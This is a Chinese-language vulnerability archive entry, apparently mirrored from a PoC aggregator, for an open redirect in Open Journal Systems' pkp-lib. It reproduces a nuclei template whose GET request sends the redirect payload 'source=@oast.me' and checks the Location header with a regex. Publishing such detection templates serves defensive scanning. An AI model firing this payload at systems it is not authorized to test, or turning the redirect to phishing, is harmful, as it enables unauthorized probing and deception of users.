---
title: 'pkp-lib-open-redirect: Open Journal Systems pkp-lib - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: public_knowledge_project
product: Open Journal Systems
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/pkp-lib-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/TalFsEYCsJB_0KdR1fJaxENFn2aM6TOsFKFhb2tlCrGmt9XzvXTwA2YhydgKMzru0hLEAsAQZFHPO577b8BUSG2zqklb4eJYUT9GrQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/open-journal-systems-pkp-lib-open-redirect_25804
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://intel.enki-guard.com/?mode=vulnerabilities&q=CVE-2024-46326
---

# pkp-lib-open-redirect: Open Journal Systems pkp-lib - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TalFsEYCsJB_0KdR1fJaxENFn2aM6TOsFKFhb2tlCrGmt9XzvXTwA2YhydgKMzru0hLEAsAQZFHPO577b8BUSG2zqklb4eJYUT9GrQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Open Journal Systems
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Public Knowledge Project pkp-lib is vulnerable to Open redirect due to a lack of input sanitization in the setLocale function.

## PoC

```yaml
id: pkp-lib-open-redirect

info:
  name: Open Journal Systems pkp-lib - Open Redirect
  author: ritikchaddha
  severity: medium
  description: |
    Public Knowledge Project pkp-lib is vulnerable to Open redirect due to a lack of input sanitization in the setLocale function.
  reference:
    - https://github.com/pkp/pkp-lib/issues/7575
  classification:
    cpe: cpe:2.3:a:public_knowledge_project:open_journal_systems:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: public_knowledge_project
    product: open_journal_systems
    fofa-query: body="pkp-lib"
  tags: pkp,ojs,open-journal-system,pkp-lib,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php/index/user/setLocale/NEW_LOCALE?source=@oast.me"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)?(?:[a-zA-Z0-9\-_\.@]*){{Hostname}}@?(?:[a-zA-Z0-9\-_\.@]*)oast\.me\/?(\/|[^.].*)?$'
# digest: 4b0a00483046022100cfbe05c4773a175d3ff4fab8c3d78d5ea39deeadfe6a31b6c764c15288c56a22022100a09f24027d57e14b8d1f8ac53ab368175541f2297ecc5a47d2030eda1c9d0b54:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pkp-lib-open-redirect-open-journal-systems-pkp-lib-open-redirect.yaml`](../../pocs/2025/2025_pkp-lib-open-redirect-open-journal-systems-pkp-lib-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/pkp-lib-open-redirect.yaml
- https://pentest-tools.com/vulnerabilities-exploits/open-journal-systems-pkp-lib-open-redirect_25804
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://intel.enki-guard.com/?mode=vulnerabilities&q=CVE-2024-46326
